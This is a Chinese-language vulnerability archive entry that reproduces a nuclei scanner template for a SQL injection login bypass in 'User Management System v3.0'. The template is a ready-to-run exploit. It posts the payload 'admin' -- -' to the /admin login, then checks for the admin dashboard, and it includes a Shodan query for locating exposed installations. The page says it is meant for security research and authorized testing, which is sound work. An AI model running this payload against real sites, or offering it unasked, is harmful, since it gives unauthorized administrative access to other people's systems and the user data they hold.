---
title: 'user-management-system-sqli: User Management/Registration & Login v3.0 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: User Management System v3.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/user-management-system-sqli.yaml
biupoc_url: https://poc.biu.life/ti/wWfa1UMENz268r1J9je0CuXJHUWoDx5-_OXjXIWzXN1eUDzPS9jGkBPyvO9tEnZarLT7Xp5bsCnZ55iz32tR-QDmMI_GL0C6ggUVN7E5UN8mML-Y02hhUJWYajRKIWEh8z5Q
references:
- https://www.exploit-db.com/exploits/51695
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/user-management-system-sqli.yaml
- https://blog.devgenius.io/exploring-the-user-registration-login-and-user-management-system-v3-0-sql-injection-exploit-ea6454f9da05
- https://www.exploit-db.com/exploits/51694
- https://github.com/guttlefish/vul/issues/8
---

# user-management-system-sqli: User Management/Registration & Login v3.0 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wWfa1UMENz268r1J9je0CuXJHUWoDx5-_OXjXIWzXN1eUDzPS9jGkBPyvO9tEnZarLT7Xp5bsCnZ55iz32tR-QDmMI_GL0C6ggUVN7E5UN8mML-Y02hhUJWYajRKIWEh8z5Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：User Management System v3.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

User Registration & Login and User Management System v3.0 admin panel has SQL vulnerability. Even though the person who discovered the vulnerability tested it in version 3.0, version 3.2 also contains the same vulnerability. It can be exploited by entering "admin' -- -" as the username parameter in the admin panel.

## PoC

```yaml
id: user-management-system-sqli

info:
  name: User Management/Registration & Login v3.0 - SQL Injection
  author: f0xy
  severity: high
  description: |
    User Registration & Login and User Management System v3.0 admin panel has SQL vulnerability. Even though the person who discovered the vulnerability tested it in version 3.0, version 3.2 also contains the same vulnerability. It can be exploited by entering "admin' -- -" as the username parameter in the admin panel.
  reference:
    - https://www.exploit-db.com/exploits/51695
    - https://phpgurukul.com/user-registration-login-and-user-management-system-with-admin-panel/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"Registration and Login System"
  tags: sqli,auth-bypass,user-management,vuln

http:
  - raw:
      - |
        POST /admin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=admin%27+--+-&password=whatever&login=

      - |
        GET /admin/dashboard.php HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Admin Dashboard"
          - "Manage Users"
          - "Signout"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d73185f3c6e20b908ed3af75960e8aaf9b8bf2d19c667e6cd4dabdcc51a4ffb4022049c6729f709fc48e1df394b6750fde4914b520b867c44f7cc3fd2d3fac9c7af5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_user-management-system-sqli-user-management-registration-login-v3-0-sql-injection.yaml`](../../pocs/2025/2025_user-management-system-sqli-user-management-registration-login-v3-0-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/user-management-system-sqli.yaml
- https://www.exploit-db.com/exploits/51695
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/user-management-system-sqli.yaml
- https://blog.devgenius.io/exploring-the-user-registration-login-and-user-management-system-v3-0-sql-injection-exploit-ea6454f9da05
- https://www.exploit-db.com/exploits/51694
- https://github.com/guttlefish/vul/issues/8
